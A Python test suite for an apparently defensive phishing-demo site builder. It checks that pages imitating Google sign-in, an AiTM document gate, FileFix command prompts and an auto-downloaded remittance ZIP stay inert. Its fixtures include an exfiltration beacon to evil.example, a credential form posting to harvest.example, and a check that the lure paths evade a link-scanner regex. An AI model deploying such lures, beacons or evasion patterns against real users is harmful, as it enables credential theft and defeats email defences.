from __future__ import annotations

import importlib.util
import json
import re
import sys
import unittest
from pathlib import Path

sys.dont_write_bytecode = True


ROOT = Path(__file__).resolve().parents[1]


def load_module(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    assert spec and spec.loader
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


class SiteSafetyTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.builder = load_module("demo_site_builder_test", ROOT / "build_site.py")
        cls.checker = load_module("demo_site_checker_test", ROOT / "check_site.py")
        cls.builder.main()
        cls.routes = json.loads((ROOT / "routes.json").read_text(encoding="utf-8"))

    def body(self, route: str) -> str:
        return (ROOT / "docs" / route / "index.html").read_text(encoding="utf-8")

    def test_google_pages_are_dense_and_inert(self) -> None:
        routes = [
            "drive/file/d/1A3fRQ2026FacilitiesRFQ/view/",
            "drive/file/d/1A3fRQ2026FacilitiesRFQ/preview/",
            "drive/drive/folders/0B2vRFQProcurementQ3/",
            "google/accounts/ServiceLogin/",
            "google/careers/jobs/results/GBR-74291/",
            "google/cloud/application-integration/captcha/",
        ]
        forbidden = re.compile(
            r"<\s*(?:form|input|button|select|textarea|script|iframe|object|embed)\b",
            re.I,
        )
        for route in routes:
            with self.subTest(route=route):
                body = self.body(route)
                self.assertIn("Sublime Security Demo Asset", body)
                self.assertIn('data-dense-preview="700x520"', body)
                self.assertIsNone(forbidden.search(body))

    def test_inert_wording_allowance_is_explicit(self) -> None:
        body = self.body("google/accounts/ServiceLogin/")
        allowed = self.checker.content_problems(body, [], "google-login")
        standard = self.checker.content_problems(body, [], "standard")
        self.assertNotIn("login, credential, CAPTCHA or challenge wording", allowed)
        self.assertIn("login, credential, CAPTCHA or challenge wording", standard)

    def test_tampered_real_input_is_rejected(self) -> None:
        body = self.body("google/accounts/ServiceLogin/").replace(
            "</body>",
            '<input type="email" name="email"></body>',
        )
        problems = self.checker.content_problems(body, [], "google-login")
        self.assertIn("active or external element", problems)

    def test_cloud_hop_is_same_host_and_registered(self) -> None:
        code = self.builder.short_code("google_cloud_captcha")
        route = next(
            item for item in self.routes["routes"] if item["path"] == f"s/{code}/"
        )
        self.assertEqual(route["kind"], "meta-refresh")
        self.assertEqual(route["content_kind"], "google-captcha-login")
        self.assertEqual(
            route["refresh_to"],
            "google/cloud/application-integration/captcha/",
        )

    # ---- doc-gate/ : AiTM (Tycoon 2FA style) ----

    def test_doc_gate_requests_cdn_cgi_rum_and_passes(self) -> None:
        body = self.body("doc-gate/")
        self.assertIn("/cdn-cgi/rum", body)
        self.assertEqual(self.checker.content_problems(body, [], "aitm-gate"), [])

    def test_doc_gate_dom_uses_exactly_five_classes(self) -> None:
        body = self.body("doc-gate/")
        classes: set[str] = set()
        for chunk in re.findall(r"""class\s*=\s*["']([^"']*)["']""", body):
            classes.update(chunk.split())
        self.assertEqual(classes, {"card", "title", "hint", "grid", "dot"})

    def test_doc_gate_rejects_a_second_script(self) -> None:
        body = self.body("doc-gate/").replace("</body>", "<script>alert(1)</script></body>")
        problems = self.checker.content_problems(body, [], "aitm-gate")
        self.assertTrue(any("exactly one inline script" in p for p in problems))

    def test_doc_gate_rejects_a_tampered_beacon(self) -> None:
        body = self.body("doc-gate/").replace(
            self.builder.AITM_BEACON_SCRIPT, "fetch('https://evil.example/steal')"
        )
        problems = self.checker.content_problems(body, [], "aitm-gate")
        self.assertTrue(any("not the allowlisted" in p for p in problems))

    def test_doc_gate_rejects_a_stray_class(self) -> None:
        body = self.body("doc-gate/").replace('class="card"', 'class="card extra"', 1)
        problems = self.checker.content_problems(body, [], "aitm-gate")
        self.assertTrue(any("classes must be exactly" in p for p in problems))

    # ---- partner-portal/sign-in/ : the one real form, narrowly excepted ----

    def test_partner_portal_form_is_allowed_for_its_kind(self) -> None:
        body = self.body("partner-portal/sign-in/")
        allowed = self.checker.content_problems(body, [], "partner-portal-form")
        self.assertNotIn("active or external element", allowed)
        self.assertNotIn("external reference", allowed)

    def test_partner_portal_form_still_fails_as_a_standard_page(self) -> None:
        body = self.body("partner-portal/sign-in/")
        standard = self.checker.content_problems(body, [], "standard")
        self.assertIn("active or external element", standard)
        self.assertIn("external reference", standard)

    def test_partner_portal_rejects_a_non_example_action(self) -> None:
        body = self.body("partner-portal/sign-in/").replace(
            "buildright-partner-auth.example", "buildright-partner-auth.com"
        )
        problems = self.checker.content_problems(body, [], "partner-portal-form")
        self.assertTrue(any(".example host" in p for p in problems))

    def test_form_on_any_other_route_still_fails(self) -> None:
        body = self.body("document-viewer/").replace(
            "</body>",
            '<form method="post" action="https://harvest.example/login">'
            '<input name="email"></form></body>',
        )
        # Even with a .example action, a form is only ever allowed on the one
        # partner-portal route; any other kind rejects it outright.
        problems = self.checker.content_problems(body, [], "standard")
        self.assertIn("active or external element", problems)

    # ---- document-open/ : FileFix + TerminalFix ----

    def test_document_open_commands_are_allowlisted_and_shown(self) -> None:
        route = next(r for r in self.routes["routes"] if r["path"] == "document-open/")
        self.assertEqual(route["kind"], "filefix")
        body = self.body("document-open/")
        self.assertTrue(route["commands"])
        for command in route["commands"]:
            self.assertIn(command, body)
            self.assertIn(command, self.checker.CLICKFIX_ALLOWED_COMMANDS)
        self.assertEqual(self.checker.content_problems(body, [], "standard"), [])

    # ---- inputs only on the partner-portal route ----

    def test_no_inputs_outside_partner_portal(self) -> None:
        input_re = re.compile(r"<\s*input\b", re.I)
        for route in self.routes["routes"]:
            path = route["path"]
            if path in ("", "partner-portal/sign-in/"):
                continue
            with self.subTest(route=path):
                self.assertIsNone(input_re.search(self.body(path)))

    # ---- remittance-files/q3/ : suspicious download ----

    def test_remittance_zip_is_deterministic_with_a_dmg_member(self) -> None:
        import zipfile

        path = ROOT / "docs" / "remittance-files" / "q3" / "Remittance_Q3_2026.zip"
        self.assertTrue(path.is_file())
        before = path.read_bytes()
        with zipfile.ZipFile(path) as archive:
            names = archive.namelist()
        self.assertIn("Remittance_Q3_2026.dmg", names)
        self.assertIn("README_SUBLIME_DEMO.txt", names)
        self.builder.main()  # rebuild and confirm byte-identical output
        self.assertEqual(path.read_bytes(), before)

    def test_remittance_page_auto_downloads_the_zip(self) -> None:
        body = self.body("remittance-files/q3/")
        self.assertIn('url=Remittance_Q3_2026.zip', body)
        self.assertIn('href="Remittance_Q3_2026.zip"', body)

    # ---- every new route and query dodges the link-analysis refusal regex ----

    def test_new_paths_and_queries_dodge_the_refusal_regex(self) -> None:
        refused = re.compile(
            r"(?i)(action=release|unsub|manage|confirm|accept|decline|reject|subscription|"
            r"preferences|verif|calendar|let(?:[-+ ]|%20)us(?:[-+ ]|%20)know|"
            r"opt(?:[-+ ]|%20)?out|terms)"
        )
        paths = [
            "secure-preview/q3-rfq/",
            "doc-gate/",
            "doc-gate/?u=casey.demo@tyrellcorp.com",
            "document-open/",
            "connect-viewer/",
            "ms-sign-in/",
            "partner-portal/sign-in/",
            "remittance-files/q3/",
            "human-check/",
        ]
        for path in paths:
            with self.subTest(path=path):
                self.assertIsNone(refused.search(path))


if __name__ == "__main__":
    unittest.main()
